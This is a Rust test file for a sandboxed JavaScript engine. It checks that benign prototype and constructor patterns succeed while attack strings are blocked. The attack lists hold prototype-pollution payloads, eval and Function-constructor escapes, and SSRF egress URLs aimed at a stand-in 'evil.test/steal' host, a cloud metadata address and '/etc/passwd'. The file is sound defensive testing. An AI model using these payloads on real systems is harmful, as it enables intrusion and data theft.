//! Counterfactual security and ECMA-262 realm-boundary laws for v0.0.6:
//! proves that benign same-origin ECMA-262 patterns (in-operator "constructor"
//! checks on plain objects, WebIDL prototype constructor re-wiring with callable
//! class constructors, and UserCtor "constructor" property definitions) succeed
//! cleanly, while true prototype pollution, W^X dynamic code, and SSRF egress
//! attacks remain strictly fail-closed.

#![forbid(unsafe_code)]

use blindbrowser::{parse_html_sanitized, JsPolicy, JsTrap, JsWord, NetCapability, RegVm};

fn new_vm() -> RegVm {
    let mut vm = RegVm::new(JsPolicy::default());
    vm.install_web_apis();
    vm
}

#[test]
fn benign_in_operator_webidl_ctor_and_user_ctor_patterns_succeed() {
    let bare = RegVm::new(JsPolicy::default());
    assert_eq!(bare.heap_len(), 0);

    let mut vm = new_vm();
    let mut doc = parse_html_sanitized("<!doctype html><html><head></head><body></body></html>");
    let res = vm
        .eval_ts_with_doc(
            r#"
            // 1. Polymer-style mixin property blacklist check: "constructor" in {}
            const blacklist = {};
            const nullProto = Object.create(null);
            nullProto.ownKey = 1;
            const hasCtorPlain = "constructor" in blacklist;
            const hasToStrPlain = "toString" in blacklist;
            const hasCtorNull = "constructor" in nullProto;
            const hasOwnNull = "ownKey" in nullProto;

            // 2. WebIDL interface prototype constructor re-wiring (callable class)
            class CustomElBase {}
            HTMLElement.prototype.constructor = HTMLElement;
            const elCtorEq = HTMLElement.prototype.constructor === HTMLElement;
            HTMLElement.prototype.constructor = CustomElBase;
            const elCtorCustom = HTMLElement.prototype.constructor === CustomElBase;
            HTMLElement.prototype.constructor = HTMLElement;

            // 3. UserCtor own "constructor" descriptor definition (Babel/SWC/Webpack pattern)
            class UserWidget {
                ping() { return 42; }
            }
            Object.defineProperty(UserWidget, "constructor", {
                value: UserWidget,
                writable: true,
                enumerable: false,
                configurable: true,
            });
            const widget = new UserWidget();

            // 4. User subclass prototype and Object.setPrototypeOf wiring
            function Base() {}
            Base.prototype.kind = "base";
            function Sub() {}
            Object.setPrototypeOf(Sub, Base);
            Object.setPrototypeOf(Sub.prototype, Base.prototype);
            Sub.prototype.constructor = Sub;
            const sub = new Sub();

            [
                hasCtorPlain,
                hasToStrPlain,
                hasCtorNull,
                hasOwnNull,
                elCtorEq,
                elCtorCustom,
                widget.ping(),
                UserWidget.constructor === UserWidget,
                sub.kind,
                sub.constructor === Sub,
            ].join("|")
            "#,
            Some(&mut doc),
        )
        .expect("benign ECMA-262 realm patterns must succeed");
    let actual = vm.format_word(res);
    assert_eq!(actual, "true|true|false|true|true|true|42|true|base|true");
    assert_ne!(actual, "false|false|true|false|false|false|0|false||false");
}

#[test]
fn true_prototype_pollution_dunder_proto_and_json_attacks_remain_blocked() {
    let mut vm = new_vm();
    let mut doc = parse_html_sanitized("<!doctype html><html><head></head><body></body></html>");

    for attack in [
        "Object.prototype.pwn = 1;",
        "Array.prototype.pwn = 1;",
        "Function.prototype.pwn = 1;",
        "Error.prototype.pwn = 1;",
        "Element.prototype.pwn = 1;",
        "({}).__proto__.pwn = 1;",
        "const o = {}; o.__proto__.pwn = 1;",
        "Object.defineProperty(Object.prototype, 'pwn', { value: 1 });",
        "Reflect.set(Object.prototype, 'pwn', 1);",
        "Reflect.set(Element.prototype, '__proto__', {});",
        "HTMLElement.prototype.constructor = 42;",
        "HTMLElement.prototype.constructor = {};",
        "HTMLElement.prototype.__proto__ = {};",
        "Object.constructor = 1;",
        "window.constructor = 1;",
        "const o = {}; o.constructor.prototype.pwn = 1;",
        "const o = {}; const k = 'constructor'; o[k]['prototype']['pwn'] = 1;",
        "const o = {}; o.constructor.defineProperty(Object.prototype, 'pwn', { value: 1 });",
        "const o = {}; o.__proto__.pwn = 1;",
        "'__proto__' in window;",
        "'constructor' in window;",
    ] {
        let res = vm.eval_ts_with_doc(attack, Some(&mut doc));
        assert_ne!(res, Ok(JsWord::from_int(1)), "attack must not succeed: {attack}");
        assert!(
            matches!(res, Err(JsTrap::PrototypePollutionBlocked)),
            "expected PrototypePollutionBlocked for `{attack}`, got {res:?}"
        );
    }
    let json_safe = vm.eval_ts_with_doc(
        r#"
        const jp = JSON.parse('{"__proto__":{"pwn":1}}');
        const dst = Object.assign({}, jp);
        Object.hasOwn(jp, "__proto__")
            && jp["__proto__"].pwn === 1
            && Object.getPrototypeOf(jp) === Object.prototype
            && Object.getPrototypeOf(dst) === jp["__proto__"]
            && typeof ({}).pwn === "undefined";
        "#,
        Some(&mut doc),
    );
    assert_eq!(json_safe, Ok(JsWord::TRUE));
}

#[test]
fn wx_dynamic_code_and_ssrf_egress_boundaries_remain_fail_closed() {
    let mut vm = new_vm();
    for wx_attack in [
        "eval('1 + 1');",
        "window.eval('1 + 1');",
        "Function('return 1')();",
        "new Function('a', 'return a')(1);",
        "(function(){}).constructor('return 42')();",
        "const o = {}; o.constructor.constructor('return 1')();",
        "setTimeout('1 + 1', 0);",
    ] {
        let res = vm.eval_ts(wx_attack);
        assert_ne!(res, Ok(JsWord::from_int(42)), "W^X attack bypassed: {wx_attack}");
        assert!(
            matches!(res, Err(JsTrap::DynamicCodeForbidden)),
            "expected DynamicCodeForbidden for `{wx_attack}`, got {res:?}"
        );
    }

    let mut net_vm = RegVm::new(JsPolicy {
        net: NetCapability {
            allowed_hosts: vec!["api.safe.test".to_string()],
        },
        ..JsPolicy::default()
    });
    net_vm.install_web_apis();
    net_vm.register_fetch_fixture("https://api.safe.test/v1/ok", "SAFE_OK");

    let mut doc = parse_html_sanitized("<!doctype html><html><head></head><body></body></html>");
    let ok_res = net_vm
        .eval_ts_with_doc("blindFetch('https://api.safe.test/v1/ok');", Some(&mut doc))
        .expect("allowlisted fetch must succeed");
    assert_eq!(net_vm.format_word(ok_res), "SAFE_OK");

    for bad_url in [
        "blindFetch('https://evil.test/steal');",
        "blindFetch('https://169.254.169.254/latest/meta-data');",
        "blindFetch('https://api.safe.test/../../etc/passwd');",
        "blindFetch('https://api.safe.test/v1/ok?k=tok_live_99');",
    ] {
        let blocked = net_vm.eval_ts_with_doc(bad_url, Some(&mut doc));
        assert_ne!(blocked, Ok(ok_res), "egress attack must not match allowlisted body: {bad_url}");
        assert!(
            matches!(blocked, Err(JsTrap::EgressBlocked(_))),
            "expected EgressBlocked for `{bad_url}`, got {blocked:?}"
        );
    }
}
